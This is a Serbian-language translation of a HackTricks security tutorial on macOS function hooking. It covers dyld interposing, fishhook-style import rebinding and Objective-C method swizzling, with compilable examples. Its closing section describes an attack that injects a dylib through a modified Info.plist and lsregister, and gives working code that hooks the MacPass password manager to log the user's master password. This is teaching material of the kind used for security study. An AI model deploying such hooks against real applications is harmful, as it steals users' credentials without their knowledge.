# <span class="translation-source-anchor" id="macos-function-hooking"></span>Presretanje funkcija u macOS-u

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Umetanje između funkcija

Napravite **dylib** sa odeljkom **`__interpose` (`__DATA___interpose`)** (ili odeljkom označenim sa **`S_INTERPOSING`**) koji sadrži torke **pokazivača na funkcije** koje upućuju na **originalne** i **zamenske** funkcije.

Zatim **ubacite** dylib pomoću **`DYLD_INSERT_LIBRARIES`** (ubacivanje između funkcija mora da se obavi pre nego što se učita glavna aplikacija). Očigledno je da se i ovde [primenjuju **ograničenja** za upotrebu promenljive **`DYLD_INSERT_LIBRARIES`** ](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>Presretanje printf-a

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> Promenljiva okruženja **`DYLD_PRINT_INTERPOSING`** može da se koristi za otklanjanje grešaka pri ubacivanju između funkcija i ispisuje njegov tok.

Imajte na umu i da se **ubacivanje između funkcija odvija između procesa i učitanih biblioteka**; ne funkcioniše sa kešom deljenih biblioteka.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Dinamičko ubacivanje između funkcija

Sada je moguće i dinamički umetnuti funkciju pomoću funkcije **`dyld_dynamic_interpose`**. To omogućava da se funkcija **programski** umetne tokom **izvršavanja** , umesto da se to radi samo na **početku**.

Potrebno je samo navesti **torke** sa **funkcijom koju treba zameniti i zamenskom** funkcijom.

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Prevezivanje tabele uvoza (u stilu fishhook-a)

Ako već možete da izvršavate kod **unutar procesa** i želite da presretnete **uvezenu C funkciju** bez ponovnog pokretanja ciljnog procesa, veoma česta primitivna tehnika je **prevezivanje simbola** (koju je popularizovao **`fishhook`**).

Umesto odeljka **`__interpose`** , ova tehnika prolazi kroz metapodatke Mach-O-a (`__LINKEDIT` -> tabela indirektnih simbola -> `__la_symbol_ptr` / `__nl_symbol_ptr`) i **prepisuje uvozni slot** koji koristi trenutna slika. Ovo je veoma korisno za presretanje funkcija u procesu koji je **već pokrenut** ili za presretanje funkcija samo u **jednoj slici** pomoću **`rebind_symbols_image`**.<sup>[[2]](#references)</sup>

> [!TIP]
> Ovo utiče samo na pozive koji zaista prolaze kroz **uvozni pokazivač**. Ako se ciljna funkcija **poziva direktno unutar iste slike**, nema uvoznog slota koji bi se mogao prepisati, pa ova tehnika neće obuhvatiti to mesto poziva.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

U novijim verzijama macOS-a, mnogi ciljevi prevezivanja više se ne nalaze na stranicama **`__DATA`** sa dozvolom upisa. Alatima za prevezivanje obično je potrebno da privremeno omoguće upis u **`__DATA_CONST`** pre nego što zakrpe pokazivač. Osim toga, na Apple Silicon-u / **`arm64e`** treba očekivati autentifikovane pokazivače i dodatnu indirekciju u **`__AUTH_CONST.__auth_got`**, pa alat za prevezivanje koji skenira samo klasične odeljke pokazivača simbola sa lenjim i bezlenjim povezivanjem može da propusti neka mesta poziva.<sup>[[3]](#references)</sup>

> [!CAUTION]
> ABI za **`arm64e`** koristi **autentifikaciju pokazivača (PAC)** za mnoge pokazivače na funkcije. Nepažljivo upisivanje pokazivača, koje je ranije funkcionisalo na Intel-u, može da pokvari mesto poziva na Apple Silicon-u. Kada pišete sopstveni alat za prevezivanje ili umetanje inline koda, budite spremni da koristite pomoćne funkcije iz **`<ptrauth.h>`** , kao što su **`ptrauth_sign_unauthenticated`** ili **`ptrauth_auth_and_resign`** , a testirajte posebno na ciljevima **`arm64e`** .

Za više detalja o **`__AUTH`**, **`__AUTH_CONST`** i **`__auth_got`**, pogledajte [ovu stranicu](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## <span class="translation-source-anchor" id="method-swizzling"></span>Zamena implementacija metoda

U Objective-C-u se metod poziva ovako: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

Potrebni su **objekat**, **metod** i **parametri**. A kada se metod pozove, **šalje se poruka** pomoću funkcije **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Objekat je **`someObject`**, metod je **`@selector(method1p1:p2:)`** , a argumenti su **value1** i **value2**.

Prateći strukture objekta, moguće je doći do **niza metoda** u kojem se nalaze **nazivi** i **pokazivači** na kod metoda **nalaze**.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Imajte na umu da se metodima i klasama pristupa na osnovu njihovih naziva, pa su ti podaci sačuvani u binarnoj datoteci i mogu se preuzeti pomoću `otool -ov </path/bin>` ili [`class-dump </path/bin>`](https://github.com/nygard/class-dump)

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Pristup sirovim metodama

Moguće je pristupiti informacijama o metodama, kao što su naziv, broj parametara ili adresa, kao u sledećem primeru:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Zamena implementacija metoda pomoću method_exchangeImplementations

Funkcija **`method_exchangeImplementations`** omogućava da se **promeni** **adresa** **implementacije** **jedne funkcije u adresu implementacije druge**.

> [!CAUTION]
> Dakle, kada se pozove jedna funkcija, **izvršava se druga**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> U ovom slučaju, ako **kod implementacije legitimnog** metoda **proverava** **naziv** **metoda** , mogao bi **da otkrije** ovu zamenu implementacija i spreči njeno izvršavanje.
>
> Sledeća tehnika nema ovo ograničenje.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Zamena implementacija metoda pomoću method_setImplementation

Prethodni način je neobičan, jer menjate implementacije dva metoda tako da zamene mesta. Pomoću funkcije **`method_setImplementation`** možete da **promenite** **implementaciju** jednog **metoda tako da koristi implementaciju drugog**.

Samo zapamtite da **sačuvate adresu implementacije originalnog metoda** ako ćete je pozivati iz nove implementacije, pre nego što je prepišete, jer će kasnije biti mnogo teže pronaći tu adresu.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Metodologija napada presretanjem

Na ovoj stranici razmotreni su različiti načini za presretanje funkcija. Međutim, oni su podrazumevali **pokretanje koda unutar procesa koji se napada**.

Да би се то урадило, најједноставнија техника је убацивање [Dyld-а помоћу променљивих окружења или отмице](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md). Међутим, претпостављам да би то могло да се уради и путем [убацивања динамичке библиотеке у процес](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port).

Међутим, обе опције су **ограничене** на **незаштићене** бинарне датотеке/процесе. Погледајте опис сваке технике да бисте сазнали више о ограничењима.

Међутим, напад пресретањем функција је веома специфичан; нападач ће то урадити да би **украо осетљиве информације из процеса** (иначе би једноставно извео напад убацивањем кода у процес). А те осетљиве информације могу се налазити у апликацијама које је корисник преузео, као што је MacPass.

Дакле, нападач би покушао или да пронађе рањивост или да уклони потпис апликације, убаци променљиву окружења **`DYLD_INSERT_LIBRARIES`** у Info.plist апликације и дода нешто попут:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

а затим **поново регистровао** апликацију:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

У ту библиотеку додајте код за пресретање којим се извлаче информације: лозинке, поруке...

> [!CAUTION]
> Имајте на уму да у новијим верзијама macOS-а, ако **уклоните потпис** бинарне датотеке апликације, а она је претходно покренута, macOS **више неће покретати апликацију** .

#### <span class="translation-source-anchor" id="library-example"></span>Пример библиотеке

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Метода свизлинга — NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: Библиотека која поједностављује динамичко поновно повезивање симбола у Mach-O бинарним датотекама](https://github.com/facebook/fishhook)
- [3] [Аутентификација показивача — документација за Clang](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


